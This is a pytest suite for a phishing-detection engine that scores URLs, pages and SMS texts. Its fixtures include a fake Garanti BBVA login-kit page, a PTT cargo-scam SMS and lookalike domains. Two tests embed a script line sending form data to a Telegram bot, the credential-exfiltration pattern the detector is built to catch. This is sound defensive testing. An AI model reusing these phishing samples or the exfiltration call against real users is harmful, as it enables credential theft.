"""Panoptes engine: offline behaviour with injected pages and domain ages."""
from datetime import UTC, datetime, timedelta

import pytest

from modules.engine import analyze, detect_kind, feeds
from modules.engine.page_signals import Page
from modules.engine.score import analyze_url
from modules.engine.signals import extract_urls, parse
from modules.engine.url_signals import url_signals

OLD = datetime.now(UTC) - timedelta(days=4000)
NEW = datetime.now(UTC) - timedelta(days=3)

LOGIN_KIT = '''<html><head><title>Garanti BBVA İnternet Şubesi</title></head><body>
<img src="/img/garanti-logo.png" alt="Garanti BBVA logo"><h1>Garanti BBVA</h1>
<form action="next.php" method="post"><input name="tckn" placeholder="TC Kimlik No"><input type="password" name="sifre">
<button>Giriş</button></form></body></html>'''
NEWS_SITE = '''<html><head><title>Daily Tech News</title></head><body><h1>Today in tech</h1>
<p>Our partners: <img src="/p/google-logo.png" alt="Google logo"> <img src="/p/meta-logo.png" alt="Meta logo"></p>
<form><input type="email" name="email" placeholder="E-posta"><input name="phone"><button>Abone ol</button></form>
<a href="#">Sign in with Google</a>''' + '<p>news text</p>' * 200 + '</body></html>'


def run(url, html=None, created=OLD, final=None):
    page = Page(final or url, 200, html) if html is not None else None
    return analyze_url(url, fetch=lambda _u: page, rdap=lambda _d: created, use_lists=False)


def codes(result):
    return {s['code'] for s in result.signals}


def test_parse_finds_the_real_registrable_domain():
    t = parse('https://paypal.com.secure-login.top/x?a=1')
    assert (t.host, t.registrable, t.label) == ('paypal.com.secure-login.top', 'secure-login.top', 'secure-login')


def test_trusted_domain_is_not_fetched_and_scores_zero():
    def boom(_u):
        raise AssertionError('trusted sites must not be fetched')
    r = analyze_url('https://www.garantibbva.com.tr/giris', fetch=boom, rdap=lambda _d: OLD, use_lists=False)
    assert r.risk == 0 and r.level == 'safe' and 'trusted_domain' in codes(r)


def test_brand_login_kit_off_brand_is_dangerous():
    r = run('https://garanti-bbva-guvenlik.top/giris', LOGIN_KIT, created=NEW)
    assert r.level == 'danger'
    assert {'brand_in_host', 'brand_login_offsite', 'new_domain', 'suspicious_tld'} <= codes(r)


def test_login_form_on_the_brands_own_domain_is_fine():
    assert run('https://www.garantibbva.com.tr', LOGIN_KIT).level == 'safe'


def test_partner_logos_and_social_login_are_not_impersonation():
    r = run('https://dailytech.example', NEWS_SITE)
    assert r.level == 'safe' and not codes(r) & {'brand_login_offsite', 'brand_on_page'}


@pytest.mark.parametrize('url,code', [
    ('https://paypa1.com/signin', 'lookalike'),
    ('https://instagram-verify.blogspot.com/', 'shared_host'),
    ('http://192.0.2.10/login', 'ip_host'),
    ('https://xn--pypal-4ve.com/', 'punycode'),
    ('https://blog.example.com/wp-content/plugins/x/login.html', 'hidden_path'),
])
def test_url_signals(url, code):
    assert code in {s.code for s in url_signals(parse(url))}


def test_short_brand_names_do_not_look_alike():
    assert 'lookalike' not in {s.code for s in url_signals(parse('https://qcloud.com'))}


def test_ordinary_words_are_not_brands_in_hostnames():
    assert 'brand_in_host' not in {s.code for s in url_signals(parse('https://orange-county-news.com'))}


def test_telegram_exfiltration_is_caught():
    html = '<form><input type="password"></form><script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script>'
    assert 'telegram_exfil' in codes(run('https://some-shop.example/login', html))


def test_unreachable_page_still_gets_url_signals():
    r = run('https://ziraat-bankasi-giris.top/', None, created=None)
    assert r.reachable is False and r.level in ('suspicious', 'danger')


def test_redirect_is_judged_at_the_landing_site():
    r = run('https://bit.ly/abc', LOGIN_KIT, final='https://garanti-onay.top/x')
    assert r.target == 'garanti-onay.top' and r.level == 'danger'


def test_sms_with_brand_and_offsite_link():
    text = 'PTT: Kargonuz adres eksikligi nedeniyle teslim edilemedi. 24 saat icinde guncelleyin: http://ptt-kargo-tr.xyz/a'
    r = analyze(text, fetch=lambda _u: None, rdap=lambda _d: None, use_lists=False)
    assert r.kind == 'sms' and r.level == 'danger'
    assert {'cargo', 'urgency', 'brand_text_offsite'} <= codes(r)


def test_plain_message_is_safe():
    r = analyze('Aksam 7de bulusalim mi?', fetch=lambda _u: None, rdap=lambda _d: None, use_lists=False)
    assert r.level == 'safe' and r.risk == 0


def test_detect_kind_and_url_extraction():
    assert detect_kind('google.com') == 'url'
    assert detect_kind('Kimden: a@b.com\nKonu: x\n\nmerhaba') == 'email'
    assert extract_urls('git: www.ornek.com/a, ve http://x.top/b.') == ['www.ornek.com/a', 'http://x.top/b']


def test_feed_listing_confirms_and_lifts_the_score(tmp_path, monkeypatch):
    monkeypatch.setattr(feeds, 'FEED_DIR', tmp_path)
    feeds._INDEX.clear()
    (tmp_path / 'openphish.txt').write_text('https://evil.example/login\nhttps://sites.google.com/view/phish\n')
    (tmp_path / 'phishing_army.txt').write_text('evil.example\n')
    assert feeds.listed_in('https://evil.example/login') == ['OpenPhish', 'Phishing Army']
    assert feeds.listed_in('https://evil.example/other') == ['OpenPhish', 'Phishing Army']  # host-level
    assert feeds.listed_in('https://sites.google.com/view/other') == []  # shared host never listed wholesale
    r = analyze_url('https://evil.example/login', fetch=lambda _u: None, rdap=lambda _d: OLD)
    assert r.listed_in == ['OpenPhish', 'Phishing Army'] and r.risk >= 90
    feeds._INDEX.clear()


def test_check_endpoint(monkeypatch):
    from fastapi.testclient import TestClient

    import modules.engine.router as router_mod
    from app.main import app
    monkeypatch.setattr(router_mod, 'analyze', lambda text: analyze(text, fetch=lambda _u: None, rdap=lambda _d: None, use_lists=False))
    with TestClient(app) as client:
        body = client.post('/api/v2/check', json={'text': 'https://paypa1-login.top/verify'}).json()
    assert body['kind'] == 'url' and body['level'] == 'danger' and body['signals'][0]['reason']


def test_mask_host_keeps_shape_not_host():
    from modules.engine.router import mask_host
    assert mask_host('paypa1-login.top') == 'p••••••n.top'
    assert mask_host('www.webmailadmin0.myfreesites.net') == 'w••••••0.m••••••s.net'
    assert 'paypa1' not in mask_host('secure.paypa1.com')


def test_recent_endpoint_masks_dedupes_and_labels(monkeypatch):
    from datetime import UTC, datetime, timedelta

    from fastapi.testclient import TestClient

    from app.database import SessionLocal
    from app.main import app
    from app.models import PhishingURL

    now = datetime.now(UTC).replace(tzinfo=None)
    with TestClient(app) as client:
        with SessionLocal() as db:
            db.query(PhishingURL).delete()
            db.add_all([
                PhishingURL(phish_id='T-1', url='https://paypa1-login.top/a', url_hash='h1', domain_norm='paypa1-login.top', target='PayPal', submission_time=now),
                PhishingURL(phish_id='T-2', url='https://paypa1-login.top/b', url_hash='h2', domain_norm='paypa1-login.top', target='PayPal', submission_time=now - timedelta(minutes=1)),
                PhishingURL(phish_id='CRAWL-3', url='https://kargo-ptt.xyz/', url_hash='h3', domain_norm='kargo-ptt.xyz', target='Other', submission_time=now - timedelta(minutes=2)),
            ])
            db.commit()
        body = client.get('/api/v2/check/recent?limit=5').json()
        with SessionLocal() as db:
            db.query(PhishingURL).delete()
            db.commit()
    assert [r['host'] for r in body] == ['p••••••n.top', 'k••••••t.xyz']
    assert body[0]['target'] == 'PayPal' and body[0]['source'] == 'PhishTank'
    assert body[1]['target'] == '' and body[1]['source'] == 'Panoptes Keşif'
    assert all('paypa1' not in r['host'] and 'kargo' not in r['host'] for r in body)


@pytest.mark.parametrize('title', ['Hesabım - Giriş Yap', 'Şifremi unuttum - Oturum aç', 'Connexion à votre compte',
                                   'Вход в аккаунт', 'Iniciar sesión', 'Anmelden – Konto'])
def test_ordinary_non_ascii_titles_are_not_homoglyph_tricks(title):
    """Turkish letters, accents and whole-Cyrillic titles are normal text, not filter evasion."""
    from modules.engine.page_signals import Page, disguised, page_signals
    assert not disguised(title)
    t = parse('https://example-shop.com/')
    html = f'<html><head><title>{title}</title></head><body>' + 'x' * 400 + '</body></html>'
    assert 'homoglyph_title' not in {s.code for s in page_signals(t, Page(t.url, 200, html))}


@pytest.mark.parametrize('title', ['Ⓛogin to your account', '𝐋𝐨𝐠𝐢𝐧 - Microsoft', 'Ｌｏｇｉｎ', 'Lоgin verify', 'Sign іn', 'Αccount verify'])
def test_styled_or_mixed_script_login_titles_are_caught(title):
    """Styled letters and Cyrillic/Greek look-alikes inside Latin words (the 'о' in Lоgin is Cyrillic)."""
    from modules.engine.page_signals import Page, disguised, page_signals
    assert disguised(title)
    t = parse('https://example-shop.com/')
    html = f'<html><head><title>{title}</title></head><body>' + 'x' * 400 + '</body></html>'
    assert 'homoglyph_title' in {s.code for s in page_signals(t, Page(t.url, 200, html))}


def test_a_brand_on_its_own_domain_is_never_brand_abuse_even_without_the_trusted_list():
    # Hard-negative evaluation (trust=False) and official domains missing from the trusted list.
    from modules.engine.url_signals import url_signals
    for url in ('https://accounts.google.com/signin', 'https://sube.garantibbva.com.tr/isube/login', 'https://www.netflix.com/login'):
        codes = {s.code for s in url_signals(parse(url), trust=False)}
        assert not codes & {'brand_in_host', 'brand_in_path', 'lookalike', 'lure_words'}, (url, codes)
    codes = {s.code for s in url_signals(parse('https://garanti-giris.top/login'), trust=False)}
    assert 'brand_in_host' in codes and 'lure_words' in codes


def test_a_brand_own_login_or_card_page_is_not_judged_on_its_form():
    from modules.engine import score as eng
    from modules.engine.page_signals import Page
    html = ('<title>İşCep Giriş</title><form><input name="kart_no"><input name="cvv">'
            '<input type="password" name="sifre"></form>' + '<p>x</p>' * 50)
    _, own, _, _ = eng.collect_url('https://www.isbank.com.tr/', fetch=lambda u: Page(u, 200, html), rdap=lambda r: None,
                                   trust=False)
    assert not {'card_form', 'password_form', 'brand_login_offsite'} & {s.code for s in own}
    _, kit, _, _ = eng.collect_url('https://isbank-giris.top/', fetch=lambda u: Page(u, 200, html), rdap=lambda r: None)
    assert {'card_form', 'brand_in_host'} <= {s.code for s in kit}
    # Exfiltration still counts on the brand's own domain (a compromised page).
    tg = html + '<script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script>'
    _, hacked, _, _ = eng.collect_url('https://www.isbank.com.tr/', fetch=lambda u: Page(u, 200, tg), rdap=lambda r: None,
                                      trust=False)
    assert 'telegram_exfil' in {s.code for s in hacked}


def test_microsoft_365_new_domain_is_microsoft():
    from modules.engine.signals import parse
    from modules.engine.url_signals import brand_owned
    assert brand_owned(parse('https://m365.cloud.microsoft/'))
